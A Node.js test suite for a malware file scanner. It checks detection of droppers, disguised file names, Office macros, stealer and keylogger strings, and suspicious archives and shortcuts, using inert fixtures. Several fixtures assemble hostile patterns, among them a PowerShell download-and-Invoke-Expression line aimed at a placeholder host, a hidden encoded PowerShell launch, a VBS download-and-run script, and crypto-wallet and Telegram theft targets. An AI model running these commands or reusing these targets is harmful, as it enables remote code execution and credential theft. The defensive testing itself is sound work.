'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { scanFile, scanPath, MAX_FILE_BYTES, END_BYTES } = require('../server/lib/scan/filescan');

const analyze = (buffer) => scanFile(buffer, 'inert-fixture.exe', { lookupHash: () => null });

// Command words are assembled from pieces, so no finished command sits in this file or on a command line.
const j = (...parts) => parts.join('');
const f08 = (name, text) => scanFile(Buffer.from(text), name, { lookupHash: () => null }).checks.find((c) => c.id === 'F08');

test('a script that only runs commands is not a dropper; one that fetches and runs still is', () => {
  const shell = j('WScript', '.Shell');
  const iex = j('Invoke', '-Expression');
  const fetch = j('Net', '.Web', 'Client).Down', 'loadString("http://example.invalid/a")');
  assert.equal(f08('admin.vbs', `Set s = CreateObject("${shell}")`).status, 'warn', 'Windows admin scripts do this');
  assert.equal(f08('admin.ps1', `${iex} $cmd`).status, 'warn');
  assert.equal(f08('get.ps1', `(New-Object ${fetch} | ${iex}`).status, 'fail');
  assert.equal(f08('run.bat', j('power', 'shell -', 'enc SQBFAFgA')).status, 'fail', 'encoded PowerShell fetches and runs in one');
  assert.equal(f08('run.bat', j('power', 'shell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -', 'enc SQBFAFgA')).status, 'fail', 'even after a long preamble');
});

test('a library named with dots is not a disguised document; a program behind a document name is', () => {
  const f05 = (name) => scanFile(Buffer.from('MZ inert'), name, { lookupHash: () => null }).checks.find((c) => c.id === 'F05').status;
  assert.equal(f05('Windows.Data.Pdf.dll'), 'pass');
  assert.equal(f05('invoice.pdf.exe'), 'fail');
  assert.equal(f05('invoice.pdf.zip'), 'fail');
});
const entropyCheck = (buffer) => analyze(buffer).checks.find((check) => check.id === 'F06');

test('file entropy keeps the packed-file warning for a uniform byte distribution', () => {
  // Only an MZ marker and synthetic bytes; this is not an executable program.
  const pattern = Buffer.from(Array.from({ length: 256 }, (_, i) => i));
  const buffer = Buffer.alloc(1024 * 1024, pattern);
  buffer.write('MZ');
  const check = entropyCheck(buffer);
  assert.equal(check.status, 'warn');
  assert.equal(check.points, 14);
  assert.match(check.detail, /8\.00 bits\/byte/);
});

test('file entropy keeps low-entropy files clear and samples only the first 4 MiB', () => {
  const prefix = Buffer.alloc(4 * 1024 * 1024);
  prefix.write('MZ');
  const pattern = Buffer.from(Array.from({ length: 256 }, (_, i) => i));
  const withTail = Buffer.concat([prefix, Buffer.alloc(6 * 1024 * 1024, pattern)]);
  const check = entropyCheck(prefix);
  assert.equal(check.status, 'pass');
  assert.equal(check.detail, 'Entropy 0.00');
  assert.deepEqual(entropyCheck(withTail), check, 'bytes beyond the entropy sample do not change the warning');
});

test('Office macro checks still distinguish auto-running and ordinary macros', () => {
  const header = Buffer.from('d0cf11e0a1b11ae1', 'hex');
  const macroCheck = (text) => scanFile(Buffer.concat([header, Buffer.from(text)]), 'inert-fixture.doc', {
    lookupHash: () => null
  }).checks.find((check) => check.id === 'F09');
  assert.equal(macroCheck('_VBA_PROJECT inert text Document_Open').points, 55);
  assert.equal(macroCheck('_VBA_PROJECT inert text ordinary macro').points, 30, 'told, without a mark for it alone');
  assert.equal(macroCheck('_VBA_PROJECT inert text ' + j('URLDownload', 'ToFile')).points, 36);
  assert.equal(macroCheck('Document_Open without any macro marker').status, 'pass');
});

// The start of an OLE file: its header, and its directory at `sector`, whose first entry says what kind of file it is.
const KIND = { installer: '84100c0000000000c000000000000046', patch: '86100c0000000000c000000000000046', word: '0609020000000000c000000000000046' };
function ole(kind, rest = '', { sector = 0, parts = [] } = {}) {
  const head = Buffer.alloc(512);
  Buffer.from('d0cf11e0a1b11ae1', 'hex').copy(head);
  head.writeUInt16LE(9, 30);
  head.writeUInt32LE(sector, 48);
  const directory = Buffer.alloc(512);
  directory.write('Root Entry', 0, 'utf16le');
  Buffer.from(KIND[kind], 'hex').copy(directory, 80);
  parts.forEach((name, i) => directory.write(name, 128 * (i + 1), 'utf16le'));
  return { head, directory, all: Buffer.concat([head, directory, Buffer.from(rest, 'latin1')]) };
}
// As in KeePassXC's and OpenJDK's own packages: three letters and a zero in a compressed part, and the helper library.
const PACKED = 'fil9yD7q0uVBA\0(V f vBa\0 macros/ USER32.dll SHGetFolderPathW ShellExecuteW SHELL32.dll';
const f09 = (data, name) => scanFile(data, name, { lookupHash: () => null }).checks.find((c) => c.id === 'F09');

test('an installer package is not taken for an Office document with macros', () => {
  for (const kind of ['installer', 'patch']) assert.equal(f09(ole(kind, PACKED).all, 'KeePassXC.msi').status, 'pass', kind);
  assert.equal(f09(ole('installer', PACKED).all, 'setup.doc').status, 'pass', 'by what it is, whatever it is called');
});

test('an Office document called .msi is still read as one, and a VBA project in an installer still speaks', () => {
  assert.equal(f09(ole('word', PACKED).all, 'setup.msi').points, 36);
  assert.equal(f09(ole('word', 'Macros/ Document_Open').all, 'setup.msi').points, 55);
  // The kind is missing, or the directory is not where the header says: Office, as before.
  const torn = ole('installer', PACKED).all;
  torn.writeUInt32LE(900000, 48);
  assert.equal(f09(torn, 'setup.msi').points, 36);
  const parts = ['VBA', '_VBA_PROJECT'];
  assert.equal(f09(ole('installer', '', { parts }).all, 'setup.msi').points, 30);
  assert.equal(f09(ole('installer', 'Document_Open', { parts }).all, 'setup.msi').points, 55);
  assert.equal(f09(ole('installer', '_VBA_PROJECT Document_Open').all, 'setup.msi').points, 55);
  assert.equal(f09(ole('installer', 'Macros/ Document_Open').all, 'setup.msi').points, 55);
});

/* ---------------------------------------------------------- a file too big to hold */

const big = (t, name, head, tail, mb = 30) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sentinel-part-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const file = path.join(dir, name);
  const fd = fs.openSync(file, 'w');
  const size = mb * 1024 * 1024;
  fs.ftruncateSync(fd, size);
  fs.writeSync(fd, head, 0, head.length, 0);
  fs.writeSync(fd, tail, 0, tail.length, size - tail.length);
  fs.closeSync(fd);
  return { file, size };
};
const check = (report, id) => report.checks.find((c) => c.id === id);
const STEALER_STRINGS = 'wallet.dat telegram desktop\\tdata metamask';

/** A stored zip that fits in `room` bytes, for the end of a file; offsets as if it starts at `at`. */
function zipEnd(name, at) {
  const n = Buffer.from(name);
  const central = Buffer.alloc(46 + n.length);
  central.writeUInt32LE(0x02014b50, 0);
  central.writeUInt16LE(n.length, 28);
  central.writeUInt32LE(at, 42);
  n.copy(central, 46);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(1, 10);
  end.writeUInt32LE(central.length, 12);
  end.writeUInt32LE(at, 16);
  return Buffer.concat([central, end]);
}

test('up to the limit a file is searched to its last byte', () => {
  const buf = Buffer.alloc(MAX_FILE_BYTES, 0x20);
  buf.write('MZ', 0, 'latin1');
  buf.write(STEALER_STRINGS, MAX_FILE_BYTES - STEALER_STRINGS.length, 'latin1');
  assert.equal(scanFile(buf, 'tool.exe', { lookupHash: () => null }).checks.find((c) => c.id === 'F07').status, 'fail', 'found past the first 8 MB');
});

test('a bigger file is read at both ends, and the report says so', (t) => {
  const { file, size } = big(t, 'setup.exe', Buffer.from('MZ inert'), Buffer.from(STEALER_STRINGS));
  const report = scanPath(file, 'setup.exe', { lookupHash: () => null });
  assert.equal(report.part, true);
  assert.equal(report.size, size);
  assert.equal(report.type, 'pe');
  assert.equal(check(report, 'F07').status, 'fail', 'the end of the file was read');
});

test('nothing in the middle of a big file is claimed', (t) => {
  const { file, size } = big(t, 'setup.exe', Buffer.from('MZ inert'), Buffer.from('end'));
  const fd = fs.openSync(file, 'r+');
  fs.writeSync(fd, Buffer.from(STEALER_STRINGS), 0, STEALER_STRINGS.length, Math.floor(size / 2));
  fs.closeSync(fd);
  const report = scanPath(file, 'setup.exe', { lookupHash: () => null });
  assert.equal(check(report, 'F07').status, 'pass');
  assert.equal(report.part, true, 'which is why the report must say part');
});

test('a big installer package says what it is from the middle of the file', (t) => {
  const sector = 15 * 1024 * 2;
  for (const [kind, points] of [['installer', 0], ['word', 36]]) {
    const { head, directory } = ole(kind, '', { sector });
    const { file } = big(t, 'setup.msi', head, Buffer.from(PACKED, 'latin1'));
    const fd = fs.openSync(file, 'r+');
    fs.writeSync(fd, directory, 0, 512, (sector + 1) * 512);
    fs.closeSync(fd);
    assert.equal(check(scanPath(file, 'setup.msi', { lookupHash: () => null }), 'F09').points, points, kind);
  }
});

test('a file at the limit is read whole, one byte over is not', (t) => {
  const at = big(t, 'a.bin', Buffer.from('x'), Buffer.from('y'), MAX_FILE_BYTES / 1024 / 1024);
  assert.equal(scanPath(at.file, 'a.bin', { lookupHash: () => null }).part, undefined);
  const dir = path.dirname(at.file);
  const over = path.join(dir, 'b.bin');
  fs.closeSync(fs.openSync(over, 'w'));
  fs.truncateSync(over, MAX_FILE_BYTES + 1);
  assert.equal(scanPath(over, 'b.bin', { lookupHash: () => null }).part, true);
});

test('a big archive is listed from its end, and an unreadable list is not called empty', (t) => {
  const size = 30 * 1024 * 1024;
  const end = zipEnd('payload.exe', size - 79);
  const { file } = big(t, 'photos.zip', Buffer.from('PK\x03\x04'), end);
  assert.equal(check(scanPath(file, 'photos.zip', { lookupHash: () => null }), 'F11').status, 'fail');

  const broken = big(t, 'photos.zip', Buffer.from('PK\x03\x04'), Buffer.from('no list here'));
  assert.equal(check(scanPath(broken.file, 'photos.zip', { lookupHash: () => null }), 'F11').status, 'skip');

  // The list starts before the part that was read.
  const before = zipEnd('payload.exe', 1024);
  const far = big(t, 'photos.zip', Buffer.from('PK\x03\x04'), before);
  assert.equal(check(scanPath(far.file, 'photos.zip', { lookupHash: () => null }), 'F11').status, 'skip');
  assert.ok(END_BYTES < size);
});

test('a ZIP64 archive is listed from its second record, not called unreadable', (t) => {
  const size = 30 * 1024 * 1024;
  const name = 'payload.exe';
  const entry = zipEnd(name, 0).subarray(0, 46 + name.length);
  const record = Buffer.alloc(56);
  const locator = Buffer.alloc(20);
  const end = Buffer.alloc(22);
  const at = size - (entry.length + 56 + 20 + 22);
  record.writeUInt32LE(0x06064b50, 0);
  record.writeBigUInt64LE(1n, 32);
  record.writeBigUInt64LE(BigInt(at), 48);
  locator.writeUInt32LE(0x07064b50, 0);
  locator.writeBigUInt64LE(BigInt(at + entry.length), 8);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(0xffff, 10);
  end.writeUInt32LE(0xffffffff, 16);
  const tail = Buffer.concat([entry, record, locator, end]);
  const report = scanPath(big(t, 'game.zip', Buffer.from('PK\x03\x04'), tail).file, 'game.zip', { lookupHash: () => null });
  assert.equal(check(report, 'F11').status, 'fail');
  assert.match(check(report, 'F11').detail, /payload\.exe/);
});

test('the Android SDK is not an Android app, whatever permissions it lists', (t) => {
  const perms = 'BIND_ACCESSIBILITY_SERVICE RECEIVE_SMS READ_SMS';
  const name = Buffer.from('AndroidManifest.xml');
  const local = Buffer.alloc(30 + name.length);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt16LE(name.length, 26);
  name.copy(local, 30);
  const size = 30 * 1024 * 1024;
  const end = zipEnd('AndroidManifest.xml', size - 87);
  end.writeUInt32LE(perms.length, 20);
  end.writeUInt32LE(perms.length, 24);
  end.writeUInt32LE(size - 87 - local.length - perms.length, 42);
  const tail = Buffer.concat([local, Buffer.from(perms), end]);
  const look = (file) => check(scanPath(big(t, file, Buffer.from('PK\x03\x04'), tail).file, file, { lookupHash: () => null }), 'F12');
  assert.equal(look('game.apk').status, 'fail', 'the manifest of a big app is found at the end');
  assert.equal(look('android.jar'), undefined);
});

/* ---------------------------------------------------------- honest files that were marked, hidden ones that were not */

const { summarize } = require('../desktop/src/downloads');
const badge = (name, data) => summarize(scanFile(Buffer.isBuffer(data) ? data : Buffer.from(data), name, { lookupHash: () => null }), null).badge;
const f10 = (body) => scanFile(Buffer.from(`%PDF-1.7\n${body}\n%%EOF`), 'form.pdf', { lookupHash: () => null }).checks.find((c) => c.id === 'F10');

test('a link to a page called launch does not start a program', () => {
  assert.equal(f10('1 0 obj <</S/URI/URI(https://example.com/launch)>> endobj').status, 'pass');
  assert.equal(f10('1 0 obj <</OpenAction <</S /Launch /F(x)>>>> endobj').points, 45);
});

test('a file that begins with a bracket is read like any other', () => {
  assert.equal(scanFile(Buffer.from('{ "theme": "dark" }'), 'config.json', { lookupHash: () => null }).type, 'json');
  assert.equal(badge('tool.ps1', '[CmdletBinding()]\nparam()\nWrite-Host ok'), null);
  assert.equal(badge('settings.ini', '[main]\nsize=2'), null);
});

test('a document compressed under its own name is not disguised; a program under one is, and gets a strong mark', () => {
  const entry = (name) => Buffer.concat([Buffer.from('PK\x03\x04'), zipEnd(name, 4)]);
  const listed = (name) => { const b = entry(name); b.writeUInt16LE(1, b.length - 14); return b; };
  const f05 = (name, data) => scanFile(data, name, { lookupHash: () => null }).checks.find((c) => c.id === 'F05').status;
  assert.equal(f05('report.pdf.zip', listed('report.pdf')), 'pass');
  assert.equal(f05('prices.csv.gz', Buffer.from('1f8b0800', 'hex')), 'pass');
  assert.equal(f05('report.pdf.zip', listed('report.js')), 'fail');
  assert.equal(f05('report.pdf.zip', listed('report.html')), 'fail', 'only documents clear it');
  assert.equal(f05('report.pdf.zip', Buffer.from('not an archive')), 'fail');
  assert.equal(badge('invoice.pdf.exe', 'MZ inert'), 'orange');
  assert.equal(badge(`invoice.pdf${' '.repeat(40)}.exe`, 'MZ inert'), 'orange');
  assert.equal(badge(`invoice${' '.repeat(40)}.exe`, 'MZ inert'), 'orange');
  assert.equal(badge('invoice\u202efdp.exe', 'MZ inert'), 'orange');
  assert.equal(badge('invoice\u202efdp.txt', 'plain words'), null, 'not a file that starts anything');
  assert.equal(badge('My Tool 2.1 setup.exe', 'MZ inert'), null);
});

test('a Windows script that saves something from the web and starts it is marked', () => {
  const ask = j('CreateObject("MSXML2', '.XML', 'HTTP")');
  const save = j('CreateObject("ADO', 'DB.Stream")\ns.Save', 'ToFile f');
  assert.equal(badge('d.vbs', `Set h = ${ask}\nSet s = ${save}\nw.Run f`), 'orange');
  assert.equal(badge('d.vbs', `Set h = ${ask}\nSet s = ${save}`), null, 'a download that starts nothing');
});

test('an internet shortcut: web addresses and this computer are silent, a program on another computer is told', () => {
  const look = (to, { bytes, name = 'Open.url' } = {}) => {
    const text = `[InternetShortcut]\r\nURL=${to}\r\nIconIndex=0\r\n`;
    const r = scanFile(bytes ? bytes(text) : Buffer.from(text), name, { lookupHash: () => null });
    return [summarize(r, null).badge, r.checks.find((c) => c.id === 'F13').status];
  };
  const up = (...p) => ['file:', '', ...p].join('/');
  const back = (...p) => ['', '', ...p].join('\\');
  for (const to of ['https://example.com/', 'https://example.com/setup.exe', 'steam://rungameid/10', 'mailto:a@example.com', up('', 'C:', 'Tools', 'calc.exe'), up('localhost', 'C:', 'calc.exe'),
    up('files.example.com', 'holiday'), up('files.example.com', 'holiday', 'list.txt')]) assert.deepEqual(look(to), [null, 'pass'], to);
  for (const to of [up('files.example.com', 'a', 'tool.exe'), up('', '', 'files.example.com', 'a', 'tool.exe'), back('files.example.com', 'a', 'tool.exe'), back('files.example.com@80', 'a', 'tool.js'),
    up('203.0.113.7', 'a', 'my%20tool%2Eexe'), up('files.example.com', 'a', 'b#c.exe'), up('files.example.com', 'a', 'tool.exe?x'), back('?', 'UNC', 'files.example.com', 'a', 'tool.exe')]) assert.deepEqual(look(to), ['orange', 'fail'], to);
  assert.deepEqual(look(up('files.example.com', 'a', 'tool.exe'), { bytes: (t) => Buffer.from(`\ufeff${t}`, 'utf16le') }), ['orange', 'fail'], 'saved as UTF-16');
  // An office's own shortcut to a program on its file server: a word in the log, no more.
  for (const to of [up('fileserver', 'apps', 'planner.exe'), back('192.168.1.20', 'apps', 'planner.exe'), up('nas.local', 'apps', 'planner.exe')]) assert.deepEqual(look(to), [null, 'warn'], to);
  const near = scanFile(Buffer.from(`[InternetShortcut]\r\nURL=${up('fileserver', 'apps', 'planner.exe')}\r\n`), 'Open.url', { lookupHash: () => null });
  assert.doesNotMatch(near.checks.find((c) => c.id === 'F13').detail, /fileserver/, 'its name goes into no log');
  assert.deepEqual(look(up('files.example.com', 'a', 'tool.exe'), { name: 'notes.txt' }), [null, 'skip'], 'only a shortcut is opened as one');
});

test('speaking of keystrokes is not recording them', () => {
  const f07 = (...words) => analyze(Buffer.from(['MZ inert', j('GetAsync', 'KeyState'), ...words].join('\0'), 'latin1')).checks.find((c) => c.id === 'F07');
  assert.equal(f07('Press the keystroke for this menu').status, 'pass');
  assert.equal(f07(j('Protects you from key', 'loggers')).status, 'pass');
  assert.equal(f07(j('key', 'log'), '[BACKSPACE]').status, 'fail');
  // The same as a .NET program keeps it, from an even and from an odd place, and in the end of a big file.
  const wide = (s) => Buffer.from(s, 'utf16le').toString('latin1');
  for (const pad of ['', '.']) {
    assert.equal(f07(j('key', 'log') + pad, wide('[BACKSPACE]')).status, 'fail', `UTF-16${pad && ', one byte on'}`);
    assert.equal(f07(j('key', 'log') + pad, wide('Press the key')).status, 'pass');
  }
  const head = Buffer.from(['MZ inert', j('GetAsync', 'KeyState'), j('key', 'log')].join('\0'), 'latin1');
  const big = scanFile(head, 'inert-fixture.exe', { lookupHash: () => null, part: { size: MAX_FILE_BYTES + 1, tail: Buffer.from('[BACKSPACE]', 'utf16le') } });
  assert.equal(big.checks.find((c) => c.id === 'F07').status, 'fail');
});

test('the measurement on real files fails when a check crashes, and only then', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sentinel-measure-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const files = path.join(dir, 'files'); fs.mkdirSync(files);
  fs.writeFileSync(path.join(files, 'tool.js'), 'let a = 1;');
  const broken = path.join(dir, 'broken.js');
  fs.writeFileSync(broken, "const c = require('crypto'); c.createHash = () => { throw new ReferenceError('broken on purpose'); };");
  const run = (...extra) => require('node:child_process').spawnSync(process.execPath, [...extra, path.join(__dirname, '../scripts/evaluate-files.js'), files], { encoding: 'utf8' });
  const good = run();
  assert.equal(good.status, 0, good.stderr);
  assert.match(good.stdout, /Left alone: 1\/1/);
  const bad = run('-r', broken);
  assert.equal(bad.status, 1);
  assert.match(bad.stdout, /errors 1[\s\S]*broken on purpose/);
});
